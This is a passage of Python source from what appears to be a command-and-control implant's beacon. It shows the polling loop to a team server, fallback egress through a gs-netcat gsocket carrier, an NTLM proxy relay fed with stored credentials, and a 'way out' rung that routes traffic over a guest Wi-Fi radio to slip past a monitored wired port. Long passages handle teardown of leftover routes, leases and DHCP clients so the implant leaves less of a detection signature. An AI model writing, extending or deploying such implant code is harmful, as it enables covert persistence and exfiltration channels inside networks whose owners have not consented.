                # a policy row rather than a constant: a first rule of
                # `gsocket` brings the carrier up on the first cycle the
                # decider may act, and one that tries a proxy first has
                # spent that cycle deliberately.
                #
                # Disabled is how this ships, and then this line is
                # exactly where and what it has always been --
                # `test_gsocket_leg.py`'s latch tests describe that case
                # and pass unchanged. A latch behind a *disabled* decider
                # would mean a stuck implant never started its carrier,
                # which is the leg not working in the shipped
                # configuration.
                #
                # The carrier has three starters now, not one: this line,
                # the same latch again at the bottom of this branch when
                # the decider is enabled, and `egress gsocket` -- which is
                # both an operator asking for it sooner and how a
                # `gsocket` rule gets it. All of them go through
                # `_gsocket_start`, which is still the only thing in this
                # process that execs a `gs-netcat`, holds the restart
                # delay and holds the attempt ceiling.
                if self.gsocket_enabled and not self._egress_enabled:
                    self._gsocket_start()
                # Resolved before the dispatch below, so an answer to the
                # rescue runs like any other tasking: assigning it inside
                # the failure arm would collect the operator's reply and
                # then drop it, because the arm that dispatches is an elif.
                rescued = self._maybe_rescue()
                if rescued:
                    # The team server answered with something to do, so it
                    # is reachable and it is deciding. For the rest of this
                    # window and not only this cycle: the rescue is one
                    # query per window, so that answer is its instruction
                    # for all of it.
                    self._rescue_answered = True
                if rescued and not tasking:
                    tasking = rescued
                if self._egress_enabled:
                    # One attempt at most, and the latch is the fallback
                    # for a cycle on which none was made -- no rule held,
                    # the rule that held had nothing to work on, the
                    # server answered, or the budget is spent. Not on the
                    # first stuck cycle: the decider may not act on it, so
                    # the carrier it would have chosen must not arrive by
                    # the back door either, or the policy's first rule
                    # could never be the thing that brought it up.
                    acted = self._egress_act()
                    may_have_acted = (self._stuck_cycles
                                      >= self._EGRESS_FIRST_ACTING_CYCLE)
                    if self.gsocket_enabled and may_have_acted and not acted:
                        self._gsocket_start()

            if tasking is None:
                self._consecutive_failures += 1
                if self._consecutive_failures > 0 and self._consecutive_failures % 5 == 0:
                    logger.info("Re-registering after %d failures", self._consecutive_failures)
                    self._registered = False
                    # The same generalisation as the preamble, and for a
                    # sharper reason: this called `_register_https`
                    # whatever the configuration, so a beacon whose only
                    # leg is gsocket posted to an empty callback URL and
                    # filed an `https` failure into its own rescue record
                    # -- a diagnostic about a leg the operator never
                    # configured, sitting beside the real reason. The
                    # fifth leg made "no HTTPS leg at all" a shipping
                    # configuration for the first time.
                    self._register_upstream()
            else:
                self._consecutive_failures = 0
                if delivered_by in _RESCUE_UPSTREAM:
                    self._leg_recovered()
                if tasking:
                    logger.debug("Tasking: %s", tasking.get("cmd", "?"))
                    self._process_tasking_batch(tasking)

            if self._consecutive_failures > 3:
                self._backoff_sleep()
            else:
                self._jittered_sleep()

    def _init_proxy(self):
        self._proxy_session = self._bound_session()

        if self.proxy_mode == "none":
            self._proxy_session.trust_env = False
            logger.info("Proxy: disabled (direct connection)")
            return

        if self._start_ntlm_relay():
            return

        if self.proxy_mode == "manual" and self.proxy_url:
            self._proxy_session.proxies = {
                "http": self.proxy_url, "https": self.proxy_url,
            }
            logger.info("Proxy: manual — %s", self.proxy_url)
            return

        discovered = self._proxy.discover_all()
        if discovered:
            logger.info("Proxy: %s", self._proxy.summary())
            non_pac = [p for p in discovered if not p.get("is_pac")]
            if non_pac:
                working = self._proxy.select_working(
                    self.callback_url.rsplit("/", 1)[0], timeout=8)
                if working:
                    self._proxy_session.proxies = self._proxy.get_urllib_proxies()
                    return
            logger.info("Proxy: no working proxy found, trying direct")
        else:
            logger.info("Proxy: none discovered, using direct connection")
        self._proxy_session.trust_env = True

    def _start_ntlm_relay(self) -> bool:
        """Start the local NTLM relay if configured. Returns True on success."""
        cfg = self._proxy_ntlm_cfg
        if not cfg.get("enabled"):
            return False

        username = cfg.get("username", "")
        password = cfg.get("password", "")
        if not username or not password:
            logger.warning("Proxy: NTLM enabled but username/password missing — skipping relay")
            return False

        host = cfg.get("host", "")
        port = int(cfg.get("port", 8080) or 8080)
        if not host:
            # No explicit upstream: reuse whatever the discovery found.
            host, port = self._discover_ntlm_upstream(port)
            if not host:
                logger.warning("Proxy: NTLM enabled but no upstream proxy configured "
                               "or discovered — skipping relay")
                return False
            logger.info("Proxy: NTLM upstream auto-discovered as %s:%d", host, port)

        try:
            relay = _NtlmProxyRelay(
                host, port, username, password,
                domain=cfg.get("domain", ""),
                workstation=cfg.get("workstation", ""),
            )
            relay.start()
        except Exception as e:
            logger.warning("Proxy: NTLM relay failed to start (%s) — falling back", e)
            return False

        self._ntlm_relay = relay
        self._proxy_session.proxies = {"http": relay.url, "https": relay.url}
        logger.info("Proxy: NTLM relay %s -> %s (identity: %s)",
                    relay.url, relay.upstream_url, relay.identity)
        return True

    def _discover_ntlm_upstream(self, default_port: int) -> tuple:
        """Find an upstream proxy host/port for the NTLM relay."""
        candidates = []
        if self.proxy_url:
            candidates.append(self.proxy_url)
        try:
            for proxy in self._proxy.discover_all():
                if not proxy.get("is_pac") and proxy.get("url"):
                    candidates.append(proxy["url"])
        except Exception as e:
            logger.debug("NTLM upstream discovery failed: %s", e)

        for url in candidates:
            netloc = url.split("://", 1)[-1].rstrip("/")
            if "@" in netloc:
                netloc = netloc.rsplit("@", 1)[1]
            host, _, port_str = netloc.partition(":")
            if not host or host.startswith("127."):
                continue
            try:
                return host, int(port_str) if port_str else default_port
            except ValueError:
                return host, default_port
        return "", default_port

    def start(self):
        self._running = True
        self._init_proxy()
        self._way_out_sweep_radio()
        self._thread = threading.Thread(
            target=self._beacon_loop, daemon=True, name="c2-beacon",
        )
        self._thread.start()

    def _way_out_sweep_radio(self) -> None:
        """Roll back a radio rung an earlier run of this process left up.

        `Beacon.stop()` rolls the rung back because what makes it useful
        -- a socket bind -- dies with the process. A process that is
        **killed** never reaches that: `raccoon-beacon.service` is
        `Restart=always`, and a SIGKILL after `TimeoutStopSec`, an OOM
        kill or a power cut on a drop box leaves the association, the
        lease, a renewing `dhclient`, the address, the source rule and
        the scoped route behind -- measured -- with the next process
        holding no bind, so `stop()` sees nothing to undo and the radio
        stays up for the life of the deployment. That is the detection
        signature this feature's own page spends a paragraph on, and
        the page's claim that stopping the beacon rolls the rung back.

        The kernel is the record, which is this rung's own ruling about
        every other question of what it installed: a source rule at its
        own priority in its own table, and no bind in this process to
        make it mean anything. The lease supplies the router, so the
        route can be named rather than guessed.

        Raises nothing, and runs only on a build with the way out on.

        **The kernel's mark is read first, and the interface second.**
        Asking `_radio_iface()` first made the whole sweep depend on a
        reader that answers "no wireless interface on this host" for
        reasons that have nothing to do with the residue -- a radio
        whose driver did not come back after the power cut that killed
        the process, a USB adapter this method's policy refuses -- and
        those are the same events. Measured on a real kernel: with the
        rule, the address and the lease all present, an interface that
        did not look like a radio made the sweep return in silence. The
        rule is the mark, the rule names the address, and the address
        names the device.

        **And the device the mark names is the device it acts on.** It
        preferred `_radio_iface()`, so `_radio_device_of` was only ever
        reached when no radio was discoverable at all -- and on a host
        where the marked address had moved, this released a lease and
        ran `iw dev <radio> disconnect` against an association an
        operator established, left the address where it actually was,
        and reported the interface clean. Measured. Where the two
        disagree the sweep does **nothing but say so**: the address
        belongs to a rung whose own radio is somewhere else, so neither
        device can be acted on honestly.

        **A rule naming an address nobody holds** -- a lease that
        expired, an address something else removed -- costs the rule
        and nothing else. The alternative was `iw dev <radio>
        disconnect` for residue that is not there.

        **And no route is deleted by guesswork here.** The install
        refuses to claim a route it found already in the table, on the
        ground that an operator may hold the same words; a first version
        of this reconstructed one from the lease and deleted it by name,
        which is that same route, one process later, with nothing
        recording whose it was. Measured: an operator's `default via
        <the guest gateway> dev <radio> table 100` went, their own rule
        at another priority then selected an empty table, and their
        traffic fell through to `main` -- the tapped port.

        What is deleted is what the **install recorded**, which is why
        it writes that down now rather than keeping it in memory this
        process does not have. What is left over beyond that is named
        rather than acted on.

        The kernel's own cleanup is **per device and per last address**,
        measured rather than assumed: a device left with no IPv4 address
        loses every route through it, in every table; a device left with
        any other address keeps them, whatever subnet that address is in
        and whether or not the gateway is still reachable through it. So
        "something else is still on the radio" is not evidence about
        whose a leftover route is -- only the install's own ledger is.

        **The interface is left up.** Whether the dead process raised it
        is not written anywhere, and downing one an operator raised is
        the harm two earlier rounds of this rung were about -- so the
        sweep drops the association, the lease, the client, the address
        and the rule, and leaves `IFF_UP` as it found it. The rollback's
        own sentence says so, and it goes on the trail.
        """
        if not self._way_out_enabled:
            return
        marked = self._radio_marked()
        if marked is None:
            # Not "no residue": every other reader in this rung says so
            # out loud, and this is the one place where what cannot be
            # read may be live.
            logger.warning(
                "way out: the kernel could not be asked whether an earlier "
                "run of this process left the radio rung up, so anything it "
                "left is still there")
            # **And on the trail.** This branch logged and returned, so
            # there was no sweep line at all -- which an operator reading
            # the trail cannot tell from "there was nothing to sweep",
            # while a displacement may be on record and an unknown route
            # in the table. `ip` missing from a unit's PATH is the
            # failure this branch exists for, and this suite has a whole
            # class about that happening. The audit still runs; the
            # replay does not, because nothing here knows what state the
            # device is in.
            self._radio_sweep_finish(
                None, False,
                "the kernel could not be asked whether this rung was left "
                "up", replay=False)
            return
        if not marked:
            # No mark, so nothing of this rung is configured -- **and a
            # route of an operator's may still be displaced.** The
            # branch below deletes the marks, so without this the record
            # outlived every chance to use it: measured, an operator's
            # table-100 default gone for the life of the deployment with
            # the ledger sitting in the state directory for ever.
            # **A displacement, not merely a record.** This asked
            # whether the file existed, and a record of an install with
            # nothing displaced is the ordinary one -- so every start
            # after a successful rung 3 wrote a sweep line claiming a
            # route had been displaced and rolled back when none had.
            # No `_radio_iface()` here: it was read into a name
            # nothing uses, left over from `_radio_route_left` losing
            # its interface parameter, and it costs a `/sys/class/net`
            # listdir plus a `realpath` per device at every start.
            record = self._radio_ledger()
            if record:
                # **Any record, not only one with a displacement.** The
                # retirement, the audit and the trail line all live in
                # `_radio_sweep_finish`, and this branch skipped it
                # whenever `displaced` was empty -- which is the state a
                # process killed between the record's write and the rule
                # add leaves. Measured: every start for the life of the
                # deployment ran one command, found no mark, and
                # returned, while the guest AP's gateway sat in the
                # operator's table, the lease address stayed on the
                # radio, an orphaned `dhclient` kept renewing, and the
                # trail never mentioned any of it.
                # `_radio_sweep_finish` counts "the branches that refuse
                # to act"; this was one it did not count.
                # `rolled` is about the replay: with nothing displaced
                # there is nothing to put back, so this branch did
                # everything there was to do. It read `False` there,
                # which the page reads as "the sweep did not finish".
                self._radio_sweep_finish(
                    [], True,
                    "no mark of this rung's was left, and a route it "
                    "displaced was still recorded" if record["displaced"]
                    else "no mark of this rung's was left, and a route it "
                         "installed was still recorded")
            return
        held = self._radio_devices_of(marked)
        if held is None:
            # The same ruling as `marked is None`, one reader over: `""`
            # here used to mean both "nobody holds it" and "the kernel
            # could not be asked", and the second answer routed into the
            # branch that deletes the rule -- the only record anywhere
            # that this rung was ever up -- and left the address, the
            # lease, the client and the association. Measured. Every
            # later sweep then finds nothing at all, which is strictly
            # worse than not sweeping.
            logger.warning(
                "way out: an earlier run of this process marked %s and the "
                "kernel could not be asked which device holds it, so the "
                "sweep will not act: deleting the rule is deleting the only "
                "record that the rung was up", ", ".join(marked))
            self._radio_sweep_finish(marked, False,
                                     "the kernel could not be asked where "
                                     "the mark is", replay=False)
            return
        radio, _why = self._radio_iface()
        devices = sorted({device for device in held.values() if device})
        stray = ["%s on %s" % (address, device)
                 for address, device in sorted(held.items())
                 if device and radio and device != radio]
        if stray or len(devices) > 1:
            # **Per address, not per list.** This asked where the
            # *first* marked address was and refused the whole sweep on
            # that answer, so one stray mark left a live rung whole --
            # measured -- and the by-hand instruction it printed paired
            # the first address with another address's device, which is
            # a command that deletes the wrong thing.
            logger.warning(
                "way out: an earlier run of this process marked %s, and %s. "
                "The sweep will not act, because an address on a device this "
                "rung cannot have put it on is not one it can undo "
                "honestly: for each, `ip rule del from <address> table %s "
                "pref %s` and `ip addr del <address>/<length> dev <that "
                "device>`, by hand",
                ", ".join("%s on %s" % (address, device or "no device")
                          for address, device in sorted(held.items())),
                "this host's radio is %s" % radio if radio
                else "they are on more than one device",
                self._RADIO_TABLE, self._RADIO_RULE_PREF)
            self._radio_sweep_finish(
                marked, False,
                "the marks are not all on this host's radio (%s)"
                % ", ".join(stray) if stray
                else "the marks are on more than one device",
                replay=False)
            return
        if not devices:
            # No device holds any of the marks: the rules, and **the
            # client**, which needs no address to be running. The first
            # form of this branch said "the rule is all there was to
            # remove" and left a `dhclient` renewing on the guest SSID
            # for the life of the device -- measured, pid alive and the
            # lease unexpired -- which is the residue this rung's own
            # rollback spends a paragraph on and the page builds its
            # detection argument on. The association is a different
            # matter and is left: `iw disconnect` against a radio this
            # rung may not be on is not its to run.
            left = []               # type: List[str]
            for address in marked:
                code, _output = self._radio_run(
                    self._radio_rule("del", address))
                if code != 0:
                    left.append(address)
            client = False
            if radio:
                client = self._radio_release(radio)
            else:
                # **And with no radio there is no client to end**, which
                # is not the same as having ended one: `not radio` read
                # as "nothing to do" in the verdict below, so a sweep
                # that could not name a device said it finished while an
                # orphaned `dhclient` -- the residue this feature's own
                # page builds its detection argument on -- went
                # unsignalled. `_WAY_OUT_RADIO_PID` names the pid for
                # whoever reads the log.
                logger.warning(
                    "way out: this host has no radio this sweep can name, so "
                    "a DHCP client an earlier run left running was not "
                    "ended; its pid is in %s", _WAY_OUT_RADIO_PID)
            logger.warning(
                "way out: an earlier run of this process left a source rule "
                "for %s in table %s and no device holds that address, so the "
                "rule%s was all there was to remove%s. An association on "
                "%s, if there is one, is left: this sweep cannot tell it "
                "from an operator's", ", ".join(marked), self._RADIO_TABLE,
                " and this rung's own DHCP client" if client else "",
                "" if not left else "; %s could not be removed"
                % ", ".join(left),
                radio or "this host's radio")
            self._radio_sweep_finish(
                marked, not left and client,
                "a source rule for an address no device holds")
            return
        # Exactly one name: more than one was refused above, and
        # `radio`, when it is known, is that name.
        iface = devices[0]
        logger.warning(
            "way out: an earlier run of this process left the radio rung up "
            "on %s (%s), and nothing in this one is bound to it -- rolling "
            "it back", iface, ", ".join(marked))
        answer, rolled = self._radio_rollback_report(
            iface, None, "an earlier run of this beacon left it up")
        if not rolled:
            # Said in full rather than summarised, because this is the
            # one teardown nobody watched the other half of: an address
            # whose lease is released and which is still on the radio is
            # a duplicate address on an open network, and the sentence
            # names it.
            logger.warning("way out: the sweep did not finish: %s", answer)
        self._radio_sweep_finish(
            marked, rolled, "an earlier run of this beacon left it up",
            answer)
        return

    def _radio_sweep_finish(self, marked: Optional[List[str]], rolled: bool,
                            why: str, answer: str = "",
                            replay: bool = True) -> None:
        """Replay the install's route ledger, then write the trail line.

        **Every branch of the sweep that acts ends here**, which is the
        fix for a measured defect: the replay sat at the bottom of the
        last branch, so the branch that deletes the marks and releases
        the client returned *before* it -- and having deleted the marks,
        no later sweep could reach the replay either, because the next
        start finds nothing to sweep. An operator's own table-100
        default was then gone for the life of the deployment with the
        trail saying the sweep rolled everything back and left nothing.

        After the branch's own commands, for the ordering reason the
        rollback's own replay carries: removing the last address on a
        device deletes every route through it, so a replay before that
        is a route restored three commands too early.
        """
        # **The audit runs even where the replay does not.** The three
        # branches that refuse to act -- the kernel could not be asked
        # whether this rung was left up, a mark this sweep cannot place,
        # marks on more than one device -- wrote a trail line and asked
        # the table nothing, so an operator's genuinely displaced route
        # stayed displaced with `route_left: ""` beside it, which reads
        # as "the table is clean". Replaying a record while refusing to
        # touch the device would be the opposite mistake, so the two are
        # separate: `replay` is for the branches that acted.
        #
        # Three, because the count was written when there were two and
        # a third arrived in the same review; a comment in that branch
        # cites this one by its number.
        replayed, refused = "", ""
        # Read **before** the replay, because the give-up arm may remove
        # or rewrite the record inside it -- and the audit then said
        # "there is no record naming it either way" about a route the
        # sweep itself had stopped recording one statement earlier.
        holding = self._radio_ledger() or {}
        if replay:
            replayed, rolled, refused = self._radio_replay_ledger(rolled)
        route = self._radio_route_left(replayed, holding.get("installed"))
        if route is None or route == holding.get("installed"):
            # **This rung's own route is still in the table, or the
            # table could not be read at all**, so whatever the branch
            # above managed, the sweep did not finish. One place,
            # because every branch ends here and each of them had its
            # own answer to this. The `None` half was the retirement's
            # ruling and not the verdict's: a sweep that could not read
            # the table skipped retiring the record -- rightly -- and
            # then said `rolled: true` on the trail, which is the one
            # field an operator reads as "the box is clean".
            rolled = False
        # **And the record is retired here when the audit says it has
        # nothing left to say.** Its removal lives in the rollback's
        # `if self._radio_route:` arm, which is never true in a fresh
        # process -- and a fresh process is the whole point of a durable
        # record. Measured over three starts: the rung's own route in
        # the operator's table, the record on the disk, and the last two
        # starts saying nothing at all. Nothing to put back, and this
        # rung's own route no longer in the table, is a record with no
        # reader left.
        record = self._radio_ledger()
        if (record and not record["displaced"] and route is not None
                and route != record["installed"]):
            self._way_out_remove(_WAY_OUT_RADIO_ROUTE_NAME)
        # **And why it did not replay, on the line itself.** The
        # refusal was in the log and the trail line carried `outcome:
        # ""` -- so a trail read after a deployment showed a sweep that
        # did not finish and said nothing about what it would not do.
        # `_radio_also` is the writer the teardown's four returns use;
        # this is the fifth caller of the same sentence.
        if (replayed and route == "" and not rolled
                and getattr(self, "_radio_only_the_table", False)):
            # **And the verdict follows, because the replay took back
            # the one thing holding it.** `_radio_only_the_table` is
            # set by the rollback when this rung's own route in table
            # %s was the *sole* reason it could not say clean -- no
            # address left, no rule left, no refused command, a table
            # it could read. The replay overwrote exactly that route
            # with the operator's, and `route == ""` is this sweep's
            # own audit agreeing. Promoting on anything less would
            # answer "clean" over an address or a rule the kernel
            # refused, which is the one direction this field must never
            # be wrong in -- measured, a promotion without this guard
            # wrote `rolled: true` about a box still carrying this
            # rung's source rule.
            rolled = True
        if replayed and holding.get("installed") and route == "":
            # **The carried-over clause goes when the replay made it
            # false.** `answer` was formatted by the rollback, *before*
            # the replay ran -- and on a fresh process that rollback
            # cannot delete the rung's own route, so it says "But table
            # N still holds `<route>`, the route this rung installed,
            # so it is **not** clean" about a route this replay has
            # since overwritten with the operator's. Measured on a real
            # kernel and with the branch's own fixture: one append-only
            # line carried that sentence beside `route_left: ''`, which
            # says the opposite, and `docs/WAY_OUT.md` calls the trail
            # the thing you read to decide whether the box is clean.
            #
            # Only the clause about the table is replaced. Whatever
            # else the rollback said it left -- an address, a rule, a
            # reading it could not take -- is still true and still
            # there, and `rolled` is still its answer.
            marker = " But table %s still holds" % self._RADIO_TABLE
            if marker in answer:
                answer = answer.split(marker, 1)[0] + (
                    " The route this rung had displaced in table %s has "
                    "been put back."
                    % self._RADIO_TABLE)
        self._way_out_sweep_said(marked, rolled, why,
                                 outcome=answer + self._radio_also(refused),
                                 route_left=route)

    def _radio_ledger(self) -> Optional[dict]:
        """The route an earlier install displaced, as a document or None."""
        found = self._way_out_read(_WAY_OUT_RADIO_ROUTE_NAME,
                                   _WAY_OUT_RADIO_ROUTE_VERSION)
        if not isinstance(found, dict):
            return None
        installed = found.get("installed")
        displaced = found.get("displaced")
        if not isinstance(installed, str) or not installed.strip():
            # Half a record is not a record: without what this rung
            # installed, a later process cannot tell its own route from
            # an operator's, and that is the whole reason this file has
            # two fields.
            return None
        if not isinstance(displaced, str):
            return None
        return found

    def _radio_replay_ledger(self, rolled: bool) -> Tuple[str, bool, str]:
        """Put back the route the install recorded.

        `(spec, rolled, refused)` -- and the third is why it did not,
        for the trail line: the refusals were in the log and the line
        carried `outcome: ""`, so a trail read after a deployment showed
        a sweep that did not finish and said nothing about what it would
        not do. `_radio_also` is the one writer of that clause.

        The record is the file `_egress_radio` writes when its own `ip
        route replace` displaces something, because the in-memory ledger
        dies with the process that took it.

        **It is given up on rather than retried for ever.** A record
        naming a device that is gone, or one the kernel refuses three
        times, was replayed at every single start -- adding a `rolled:
        false` line to the trail and a warning to the log, about a rung
        whose own rollback was clean, for the life of the deployment.
        The trail is what an operator reads to decide whether the box is
        clean, so a line that cannot come true is worse than no line.
        """
        found = self._radio_ledger()
        if found is None or not found["displaced"]:
            # A record of an install with nothing displaced is the
            # ordinary case -- the rung's own route is what it says, and
            # there is nothing of anybody else's to put back. It is
            # removed by the rollback that takes that route out.
            return "", rolled, ""
        spec, why_not = self._radio_replayable(found["displaced"])
        if why_not:
            logger.warning("way out: %s (%r in %s)", why_not,
                           found["displaced"], _WAY_OUT_RADIO_ROUTE_NAME)
            # **And whether the drop stuck.** This threw the write's
            # answer away and said "the displacement is dropped" on the
            # trail, which is the one line an operator reads to learn
            # the route is no longer claimed -- so on a read-only `/opt`
            # or a full disk the sentence was false and the record came
            # back at the next start to say it again, for ever.
            # `_radio_ledger_tried` was given this ruling in the same
            # round and this arm was not: the same two lines, one
            # caller over.
            if not self._radio_ledger_forget_displacement(found):
                return ("", False,
                        "%s, and the displacement could not be dropped from "
                        "the record, which this process cannot write, so the "
                        "next start will try again" % why_not)
            return "", False, "%s, so the displacement is dropped" % why_not
        holds, _already = self._radio_table_route("")
        if holds is None or (holds and holds != found["installed"]):
            # **`None` is refused too.** It is falsy, so a table nobody
            # could read passed this guard and the replay went out
            # blind: one trail line then carried `route_left: null` --
            # "I could not read that table" -- beside `rolled: true` --
            # "I put the route back". The reader's own docstring names
            # this method as the one that needs the difference.
            logger.warning(
                "way out: an earlier run of this process displaced `%s` in "
                "table %s and that table %s -- so the record is kept and "
                "nothing is replayed: putting it back would take whatever "
                "is there now out", spec, self._RADIO_TABLE,
                "could not be read" if holds is None
                else "now holds `%s`, which is neither this rung's own "
                     "route nor nothing" % holds)
            # **And this refusal counts.** It returned before the
            # counter, so a record the sweep refuses to replay was
            # retried at every start for ever -- six starts measured,
            # six identical lines -- which is the harm the counter was
            # built beside, one branch over.
            return ("", False,
                    "the route this rung displaced in table %s is **not** "
                    "put back, because that table %s, so %s"
                    % (self._RADIO_TABLE,
                       "could not be read" if holds is None
                       else "now holds something this rung did not put "
                            "there",
                       self._radio_ledger_tried(found, output="")))
        code, output = self._radio_run(self._radio_replace(spec))
        if code == 0:
            logger.warning(
                "way out: the sweep put back the route an earlier run of "
                "this process displaced in table %s (%r)",
                self._RADIO_TABLE, spec)
            self._way_out_remove(_WAY_OUT_RADIO_ROUTE_NAME)
            # **`rolled` is left alone, deliberately.** This replay
            # does take back the route the rollback could not -- a
            # fresh process has `self._radio_route == ""`, so
            # `_radio_rollback_report` never deletes the rung's own
            # route and writes `rolled: false` over it -- but `rolled`
            # false has other causes in the same report: an address the
            # kernel would not remove, a source rule it refused, a
            # reading it could not take. Promoting here would answer
            # "clean" over any of those, which is the one direction
            # this trail must never be wrong in. Measured: with an
            # `ip rule del` refused, promotion wrote `rolled: true`
            # about a box still carrying this rung's rule.
            #
            # What *was* wrong is the **sentence**, which
            # `_radio_sweep_finish` now re-derives: it quoted a route
            # this arm had already overwritten, so one line said "it is
            # **not** clean" beside `route_left: ''`. The field stays
            # conservative and the prose stops contradicting it.
            return spec, rolled, ""
        return ("", False,
                "the route this rung displaced in table %s could not be put "
                "back (%s), so %s"
                % (self._RADIO_TABLE, output.strip(),
                   self._radio_ledger_tried(found, output)))

    @staticmethod
    def _radio_also(refused: str) -> str:
        """The refused-replay clause, for **every** way out of a rollback.

        One writer, because there are four returns past the replay and
        the clause was appended to two of them: a sentence that names
        one thing left behind and not the other is a sentence an
        operator reads as complete. The two that dropped it are the
        ones for a kernel that could not be asked what is left, which
        is exactly when the operator needs both facts.
        """
        if not refused:
            return ""
        # Neutral about what happens to the record, because the callers
        # are not: a table that has moved on keeps the record for the
        # next start, and a record that can never come true has its
        # displacement dropped. Each reason says which.
        return " And %s. The warning log says so too." % refused

    def _radio_replayable(self, spec: str) -> Tuple[str, str]:
        """`(what to hand `ip route replace`, why not)` for a record.

        **One guard, because there are two replays.** The sweep's got a
        shape check, an `nhid` ruling and a device check; the teardown's
        five screens up got none of them and was handed
        `self._radio_displaced`, which is filled *from this file*
        whenever the attempt displaced nothing of its own. So the one
        durable, externally-writable input the sweep refuses to hand to
        the kernel unvalidated, its sibling handed over directly -- and
        this method's own comments say twice that a question asked in
        two places is one question.

        What the reader can produce: `default via <gw> dev <iface>` and
        its variants, a device-only `default dev <iface> scope link`, a
        multipath default whose legs are joined, and a **typed** default
        -- `blackhole default` and its seven siblings, which carry the
        type first and may carry no device at all. Anything else is
        corruption or a plant, and this is the second line behind the
        ownership test.
        """
        parts = spec.split()
        # **Every `dev` in the spec**, because a multipath default has
        # one per leg and `index` finds the first: the existence check
        # below then asked about one leg and replayed a spec naming
        # devices that may be gone, which `ip route replace` refuses
        # whole.
        devices = [where + 1 for where, word in enumerate(parts)
                   if word == "dev" and where + 1 < len(parts)]
        devices = [parts[where] for where in devices]
        device = devices[0] if devices else ""
        kind = parts[0] if parts[:1] and parts[0] in _RADIO_ROUTE_TYPES else ""
        destination = parts[1:2] if kind else parts[:1]
        # A device is required of an untyped default, because every
        # untyped default this reader can produce has one -- `ip route
        # show` names the device of a `via` route and of a multipath leg
        # alike. The shape used to be asked in two steps that did not
        # compose: a `local 10.0.0.0/8 dev lo` had its device zeroed by
        # the first and was exempted from the refusal by the second.
        if (destination != ["default"] or ("dev" in parts and not device)
                or not (device or kind)):
            return "", ("the record of a route this rung displaced is not a "
                        "shape `ip route replace` takes")
        if "table" in parts:
            # **A `table` token redirects the whole command.**
            # `_radio_replace` puts the table first and its docstring
            # says "one place for the order, so there is one fact to get
            # wrong" -- but the kernel takes the **last** `table`, so a
            # record carrying one of its own overrides it. Measured:
            #
            #   ip route replace table 100 default nhid 7 table 200 src S
            #       rc 0, and the route lands in table **200**
            #   ip route replace table 100 default via X dev d0 table main
            #       rc 0, and the route lands in the host's **main** table
            #
            # So the one durable, externally-writable input this rung
            # reads could aim a default route at the host's real routing
            # table -- which is `nac_bypass`'s territory and emphatically
            # not this rung's. `_way_out_read`'s ownership test is the
            # first line against that; this is the second, and a `table`
            # is the one token the second line has to refuse, because
            # this reader can never produce it: `ip route show table
            # 100` does not print the table it was asked about.
            return "", ("the record of a route this rung displaced names a "
                        "routing table of its own, which this rung never "
                        "writes and which would redirect the replay")
        if "nhid" in parts:
            # **A nexthop-object route goes back by its id alone.** `ip
            # route show` prints one as `default nhid 7 via 10.0.0.1 dev
            # d0` -- the id *and* the hop it resolved to -- and handing
            # that back is `Error: Nexthop specification and nexthop id
            # are mutually exclusive.`, exit 2. So the *printed spec* is
            # not a spec `ip` takes; the **route** is, and `ip route
            # replace table <n> default nhid 7` restores it verbatim --
            # measured, for a single hop and for a group, where it
            # brings both legs back. An earlier version of this read the
            # first fact and dropped the record, which threw away an
            # operator's route that one command could have restored,
            # under a trail line saying nothing could be done.
            #
            # The id is the route's identity, so replaying it is more
            # faithful than the legs the kernel re-derives from it. If
            # the object is gone the `replace` answers `Nexthop id does
            # not exist.` (rc 2, measured) and the give-up counter
            # handles it like any other refusal.
            #
            # `nac_bypass._displaced_routes` refuses `nhid` outright,
            # and that stays: its teardown bounces the bridge, which
            # takes the nexthop object with it, so there the id names
            # nothing by the time the replay runs. Rung 3 bounces
            # nothing of the operator's.
            #
            # **Only the nexthop specification comes off, not the
            # route's attributes.** The first form of this rebuilt the
            # spec as everything before `nhid` plus the id, which threw
            # away every token the kernel prints *after* the resolved
            # hop -- and those are the route, not the nexthop.
            # Measured, four shapes, each put back verbatim once the
            # attributes ride along:
            #
            #   default nhid 7 via A dev d0 src S
            #   default nhid 7 via A dev d0 proto static src S mtu 1400
            #   default nhid 9 dev d0 src S          (a device-only object)
            #   default nhid 10 src S nexthop ... nexthop ...   (a group)
            #
            # So `ip route replace table 100 default nhid 7 src S` is rc
            # 0 and restores `src S`, and the old rebuild emitted
            # `default nhid 7`: an operator's preferred source address
            # silently dropped from a route this rung claims to have put
            # back. `src` is the one that bites -- it decides which
            # address the host's own traffic leaves by -- and `mtu` is
            # the one that breaks a tunnel.
            if parts.count("nhid") > 1 or parts.index("nhid") + 1 >= len(
                    parts):
                return "", ("the record of a route this rung displaced names "
                            "an `ip nexthop` object oddly")
            rebuilt, at = [], 0
            while at < len(parts):
                word = parts[at]
                if word == "nexthop":
                    # A group's legs, on `ip route show`'s continuation
                    # lines: the kernel re-derives every one of them
                    # from the id, and naming them beside it is the
                    # same refusal as naming one `via`.
                    break
                # `via` and `dev`, and not `weight`: a weight is only
                # ever printed on a `nexthop` leg, which the break
                # above has already taken -- and `ip route add default
                # nhid 7 weight 5` is `Error: either "to" is duplicate,
                # or "weight" is a garbage`, exit 255, so the kernel
                # cannot produce one here either. Measured. A `weight`
                # stood in this tuple and nothing could reach it.
                if word in ("via", "dev"):
                    at += 2
                    # `via inet6 <addr>` and `via inet <addr>`: the
                    # family word sits between, so a two-token skip
                    # would leave the address behind as an attribute.
                    if (word == "via" and at - 1 < len(parts)
                            and parts[at - 1] in ("inet", "inet6")):
                        at += 1
                    continue
                rebuilt.append(word)
                at += 1
            return " ".join(rebuilt), ""
        # **Only when sysfs can be asked at all.** `os.path.exists` on a
        # host with no `/sys/class/net` -- a test host, a container
        # without sysfs -- answers False for every device, which would
        # drop every record as "that device is gone". The same ruling
        # the rest of this rung carries: a reading that could not be
        # taken is not an answer.
        if devices and os.path.isdir(_RADIO_SYSFS):
            gone = [name for name in devices
                    if not os.path.exists("%s/%s" % (_RADIO_SYSFS, name))]
            if gone:
                return "", ("the route this rung displaced was through %s, "
                            "which does not exist any more"
                            % ", ".join(gone))
        return spec, ""

    def _radio_ledger_put(self, record: dict) -> bool:
        """Write the record and read it back. False when it did not stick.

        `_way_out_write` logs a failure and returns, which it says
        "costs the operator the trail and nothing else" -- true of every
        other file this feature writes and **not** of this one. On a
        read-only `/opt` or a full disk the give-up left the
        displacement on record while its own sentence said the record
        had been dropped, and `tries` never advanced: a three-start
        bound that is no bound, with the same `rolled: false` line at
        every start for ever. The identity request already reads itself
        back for the same reason.
        """
        self._way_out_write(_WAY_OUT_RADIO_ROUTE_NAME, record)
        found = self._way_out_read(_WAY_OUT_RADIO_ROUTE_NAME,
